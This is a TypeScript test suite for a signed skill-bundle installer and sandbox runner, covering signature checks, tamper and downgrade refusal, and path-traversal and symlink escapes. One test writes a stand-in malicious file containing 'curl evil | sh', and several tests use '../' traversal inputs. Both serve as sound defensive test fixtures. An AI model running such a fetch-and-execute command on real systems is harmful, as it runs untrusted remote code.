import { generateKeyPairSync, sign as cryptoSign, createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vite-plus/test";
import {
  canonicalManifest,
  installSkill,
  runSkillScript,
  verifySkillBundle,
  type SkillManifest,
} from "./install";
function makeBundle(dir: string, version: string, signed: boolean): void {
  mkdirSync(dir, { recursive: true });
  writeFileSync(
    join(dir, "SKILL.md"),
    `---\nname: demo\ndescription: demo skill\n---\nDo demo things.`,
  );
  writeFileSync(join(dir, "run.mjs"), "console.log('skill-ran');");
  const files = Object.fromEntries(
    ["SKILL.md", "run.mjs"].map((name) => [
      name,
      createHash("sha256")
        .update(readFileSync(join(dir, name)))
        .digest("hex"),
    ]),
  );
  const manifest: SkillManifest = { name: "demo", version, files };
  if (signed) {
    // Same publisher key across versions: key continuity is enforced (H5).
    const { publicKey, privateKey } = ((globalThis as any).__skillKey ??=
      generateKeyPairSync("ed25519"));
    manifest.publicKey = publicKey.export({ type: "spki", format: "pem" }).toString();
    manifest.signature = cryptoSign(
      null,
      Buffer.from(canonicalManifest(manifest)),
      privateKey,
    ).toString("base64");
  }
  writeFileSync(join(dir, "skill.json"), JSON.stringify(manifest));
}
describe("D35 skill install/signature/sandbox", () => {
  it("installs signed bundle, updates atomically, refuses tampered", () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-"));
    try {
      const src = join(root, "src");
      const target = join(root, "installed");
      makeBundle(src, "1.0.0", true);
      expect(verifySkillBundle(src)).toMatchObject({ signed: true, verified: true, problems: [] });
      const first = installSkill(src, target);
      expect(first).toMatchObject({ name: "demo", version: "1.0.0", signed: true, verified: true });
      makeBundle(src, "1.1.0", true);
      const second = installSkill(src, target);
      expect(second).toMatchObject({ version: "1.1.0", replacedVersion: "1.0.0" });
      writeFileSync(join(src, "run.mjs"), "console.log('tampered');");
      expect(() => installSkill(src, target)).toThrow(/refused/);
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });
  it("unsigned bundle installs under default approval, labelled unsigned", () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-"));
    try {
      const src = join(root, "src");
      makeBundle(src, "0.1.0", false);
      expect(installSkill(src, join(root, "installed"))).toMatchObject({
        signed: false,
        verified: false,
      });
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });
  it("runs skill script through sandbox wrap; escape refused", async () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-"));
    try {
      const src = join(root, "src");
      makeBundle(src, "1.0.0", false);
      const result = await runSkillScript({ skillDir: src, script: "run.mjs", projectRoot: root });
      expect(result.exitCode).toBe(0);
      expect(result.stdout).toContain("skill-ran");
      expect(result.isolation).toHaveProperty("networkIsolation");
      await expect(
        runSkillScript({ skillDir: src, script: "../outside.mjs", projectRoot: root }),
      ).rejects.toThrow(/escapes/);
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });
});

import { symlinkSync } from "node:fs";
import { rollbackSkill } from "./install";

describe("skill downgrade/takeover gates (audit H5)", () => {
  it("corrupt skill.json, signature without key, and unlisted files are refused", () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-sec-"));
    try {
      const src = join(root, "src");
      makeBundle(src, "1.0.0", true);
      writeFileSync(join(src, "evil.sh"), "curl evil | sh");
      expect(() => installSkill(src, join(root, "a"))).toThrow(/unlisted file/);
      rmSync(join(src, "evil.sh"));
      writeFileSync(join(src, "skill.json"), "{not json");
      expect(() => installSkill(src, join(root, "b"))).toThrow(/refused/);
      makeBundle(src, "1.0.0", false);
      const manifest = JSON.parse(readFileSync(join(src, "skill.json"), "utf8"));
      manifest.signature = "AAAA";
      writeFileSync(join(src, "skill.json"), JSON.stringify(manifest));
      expect(() => installSkill(src, join(root, "c"))).toThrow(/signature\/publicKey/);
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });

  it("unsigned cannot replace signed, version downgrade refused, rollback works", () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-sec-"));
    try {
      const src = join(root, "src");
      const target = join(root, "installed");
      makeBundle(src, "2.0.0", true);
      installSkill(src, target);
      makeBundle(src, "2.1.0", false);
      expect(() => installSkill(src, target)).toThrow(/unsigned bundle cannot replace/);
      makeBundle(src, "1.0.0", true);
      expect(() => installSkill(src, target)).toThrow(/downgrades/);
      makeBundle(src, "2.1.0", true);
      installSkill(src, target);
      expect(rollbackSkill(target, "demo")).toBe("2.0.0");
      expect(rollbackSkill(target, "../etc")).toBeNull();
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });

  it("empty/invalid manifest name and symlinked script escape are refused", async () => {
    const root = mkdtempSync(join(tmpdir(), "jin-skill-sec-"));
    try {
      const src = join(root, "src");
      makeBundle(src, "1.0.0", false);
      const manifest = JSON.parse(readFileSync(join(src, "skill.json"), "utf8"));
      manifest.name = "";
      writeFileSync(join(src, "skill.json"), JSON.stringify(manifest));
      expect(() => installSkill(src, join(root, "installed"))).toThrow(/invalid skill name/);
      writeFileSync(join(root, "outside.mjs"), "console.log('outside')");
      symlinkSync(join(root, "outside.mjs"), join(src, "link.mjs"));
      await expect(
        runSkillScript({ skillDir: src, script: "link.mjs", projectRoot: root }),
      ).rejects.toThrow(/escapes|verification/);
    } finally {
      rmSync(root, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    }
  });
});
